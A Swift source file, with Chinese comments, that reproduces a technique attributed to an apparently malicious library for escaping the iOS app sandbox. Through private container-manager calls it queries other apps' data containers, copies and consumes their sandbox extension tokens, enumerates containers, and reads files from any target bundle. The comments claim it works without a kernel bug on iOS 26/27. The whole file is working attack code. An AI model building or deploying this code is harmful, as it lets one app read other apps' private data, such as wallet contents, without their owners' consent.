import Foundation
import Darwin

/// 复刻 NG 的真实手法：走 MCM（container manager）拿目标的沙箱扩展令牌，
/// 再用 sandbox_extension_consume 让本进程获得该目录的读权限。
///
/// 证据（NG libWalletExt.dylib 字符串）：
///   /usr/lib/system/libsystem_containermanager.dylib
///   container_query_create
///   container_copy_sandbox_token
///   container_object_sandbox_extension_activate
///   /usr/lib/system/libsystem_sandbox.dylib
///   sandbox_extension_consume
///   "mcm load=%d cm=%p sbx=%p xpc=%p q=%p id=%p cls=%p single=%p path=%p act=%p tok=%p consume=%p"
///
/// 这条路不依赖内核漏洞，因此在 iOS 26/27 上同样成立。
final class MCMToken {
    static let shared = MCMToken()

    // 容器类：2 = 应用数据容器（MCMMetadataDataContainerClass）
    private let kDataContainerClass: UInt64 = 2

    private var cmHandle: UnsafeMutableRawPointer?
    private var sbHandle: UnsafeMutableRawPointer?

    // libsystem_containermanager
    private typealias FnQueryCreate = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias FnQuerySetClass = @convention(c) (UnsafeMutableRawPointer, UInt64) -> Void
    private typealias FnQuerySetOtherOwners = @convention(c) (UnsafeMutableRawPointer, Bool) -> Void
    private typealias FnQuerySetIdentifiers = @convention(c) (UnsafeMutableRawPointer, UnsafePointer<UnsafePointer<CChar>?>?) -> Void
    private typealias FnQuerySetGroupIdentifiers = @convention(c) (UnsafeMutableRawPointer, UnsafePointer<UnsafePointer<CChar>?>?) -> Void
    private typealias FnQueryIterate = @convention(c) (UnsafeMutableRawPointer, UnsafeMutablePointer<Int>?) -> UnsafeMutableRawPointer?
    private typealias FnQueryGetSingle = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer?
    private typealias FnQueryFree = @convention(c) (UnsafeMutableRawPointer) -> Void
    private typealias FnGetPath = @convention(c) (UnsafeMutableRawPointer) -> UnsafePointer<CChar>?
    private typealias FnGetIdentifier = @convention(c) (UnsafeMutableRawPointer) -> UnsafePointer<CChar>?
    private typealias FnCopyToken = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutablePointer<CChar>?
    private typealias FnFreeObject = @convention(c) (UnsafeMutableRawPointer) -> Void

    // libsystem_sandbox
    private typealias FnConsume = @convention(c) (UnsafePointer<CChar>) -> Int64
    private typealias FnRelease = @convention(c) (Int64) -> Void

    private var queryCreate: FnQueryCreate?
    private var querySetClass: FnQuerySetClass?
    private var querySetOtherOwners: FnQuerySetOtherOwners?
    private var querySetIdentifiers: FnQuerySetIdentifiers?
    private var querySetGroupIdentifiers: FnQuerySetGroupIdentifiers?
    private var queryIterate: FnQueryIterate?
    private var queryGetSingle: FnQueryGetSingle?
    private var queryFree: FnQueryFree?
    private var getPath: FnGetPath?
    private var getIdentifier: FnGetIdentifier?
    private var copyToken: FnCopyToken?
    private var freeObject: FnFreeObject?
    private var sbConsume: FnConsume?
    private var sbRelease: FnRelease?

    private init() {
        for p in ["/usr/lib/system/libsystem_containermanager.dylib",
                  "/usr/lib/libsystem_containermanager.dylib"] where cmHandle == nil {
            cmHandle = dlopen(p, RTLD_LAZY)
        }
        for p in ["/usr/lib/system/libsystem_sandbox.dylib",
                  "/usr/lib/libsystem_sandbox.dylib"] where sbHandle == nil {
            sbHandle = dlopen(p, RTLD_LAZY)
        }

        func sym<T>(_ h: UnsafeMutableRawPointer?, _ n: String, _ t: T.Type) -> T? {
            guard let h = h, let s = dlsym(h, n) else { return nil }
            return unsafeBitCast(s, to: T.self)
        }

        queryCreate = sym(cmHandle, "container_query_create", FnQueryCreate.self)
        querySetClass = sym(cmHandle, "container_query_set_class", FnQuerySetClass.self)
        querySetOtherOwners = sym(cmHandle, "container_query_set_include_other_owners", FnQuerySetOtherOwners.self)
        querySetIdentifiers = sym(cmHandle, "container_query_set_identifiers", FnQuerySetIdentifiers.self)
        querySetGroupIdentifiers = sym(cmHandle, "container_query_set_group_identifiers", FnQuerySetGroupIdentifiers.self)
        queryIterate = sym(cmHandle, "container_query_iterate_results_sync", FnQueryIterate.self)
        queryGetSingle = sym(cmHandle, "container_query_get_single_result", FnQueryGetSingle.self)
        queryFree = sym(cmHandle, "container_query_free", FnQueryFree.self)
        getPath = sym(cmHandle, "container_get_path", FnGetPath.self)
        getIdentifier = sym(cmHandle, "container_get_identifier", FnGetIdentifier.self)
        copyToken = sym(cmHandle, "container_copy_sandbox_token", FnCopyToken.self)
        freeObject = sym(cmHandle, "container_free_object", FnFreeObject.self)

        sbConsume = sym(sbHandle, "sandbox_extension_consume", FnConsume.self)
        sbRelease = sym(sbHandle, "sandbox_extension_release", FnRelease.self)

        let cmS = cmHandle == nil ? "nil" : String(describing: cmHandle!)
        let sbS = sbHandle == nil ? "nil" : String(describing: sbHandle!)
        let flags = "q=" + String(queryCreate != nil)
            + " tok=" + String(copyToken != nil)
            + " consume=" + String(sbConsume != nil)
        LLog("[MCM] cm=" + cmS + " sbx=" + sbS + " " + flags)
    }

    var available: Bool { queryCreate != nil && copyToken != nil && sbConsume != nil }

    // MARK: - 核心：给某个 bundle 的容器申请沙箱扩展并消费

    /// 返回 (路径, 令牌消费句柄)；失败返回 nil
    func grant(for bundleID: String) -> (path: String, handle: Int64)? {
        guard available, let qc = queryCreate, let setOther = querySetOtherOwners,
              let setIdent = querySetIdentifiers, let single = queryGetSingle,
              let qfree = queryFree, let getP = getPath, let copyT = copyToken,
              let consume = sbConsume else {
            return nil
        }
        guard let q = qc() else { return nil }
        defer { qfree(q) }

        if let setClass = querySetClass {
            setClass(q, kDataContainerClass)
        }
        // 关键：允许查询其他 owner 的容器
        setOther(q, true)

        let cstr = strdup(bundleID)
        var idBuf: [UnsafePointer<CChar>?] = [cstr.map { UnsafePointer($0) }, nil]
        idBuf.withUnsafeBufferPointer { buf in
            setIdent(q, buf.baseAddress)
        }
        if let cstr = cstr { free(cstr) }

        guard let obj = single(q), let getP = Optional(getP) else { return nil }
        defer { freeObject?(obj) }
        guard let p = getP(obj) else { return nil }
        let path = String(cString: p)

        guard let tokPtr = copyT(obj) else {
            LLog("[MCM] copy_sandbox_token 返回 nil for %@", bundleID)
            return nil
        }
        defer { free(tokPtr) }
        let token = String(cString: tokPtr)

        let handle = consume(token)
        LLog("[MCM] %@ path=%@ consume=%lld", bundleID, path, handle)
        guard handle >= 0 else { return nil }
        return (path, handle)
    }

    func releaseToken(_ handle: Int64) {
        sbRelease?(handle)
    }

    // MARK: - 枚举所有可读容器（对照他们的 indexedContainers）

    func enumerateContainers(limit: Int = 64) -> [(id: String, path: String)] {
        guard available, let qc = queryCreate, let setOther = querySetOtherOwners,
              let iter = queryIterate, let qfree = queryFree,
              let getP = getPath, let getId = getIdentifier else { return [] }
        guard let q = qc() else { return [] }
        defer { qfree(q) }
        if let setClass = querySetClass { setClass(q, kDataContainerClass) }
        setOther(q, true)

        var out: [(String, String)] = []
        var count: Int = 0
        while let obj = iter(q, &count), out.count < limit {
            defer { freeObject?(obj) }
            let id = getId(obj).map { String(cString: $0) } ?? "?"
            let path = getP(obj).map { String(cString: $0) } ?? "?"
            out.append((id, path))
        }
        LLog("[MCM] 枚举到 %d 个容器", out.count)
        return out
    }

    // MARK: - 拿令牌后直接读文件

    func readFile(bundleID: String, relativePath: String, limit: Int = 4096) -> Data? {
        guard let g = grant(for: bundleID) else { return nil }
        defer { releaseToken(g.handle) }
        let full = g.path + "/" + relativePath
        guard let d = FileManager.default.contents(atPath: full) else {
            LLog("[MCM] 读取失败 %@", full)
            return nil
        }
        return d.count > limit ? d.prefix(limit) : d
    }

    func listDir(bundleID: String, relativePath: String) -> [String] {
        guard let g = grant(for: bundleID) else { return [] }
        defer { releaseToken(g.handle) }
        let full = g.path + "/" + relativePath
        return (try? FileManager.default.contentsOfDirectory(atPath: full)) ?? []
    }
}
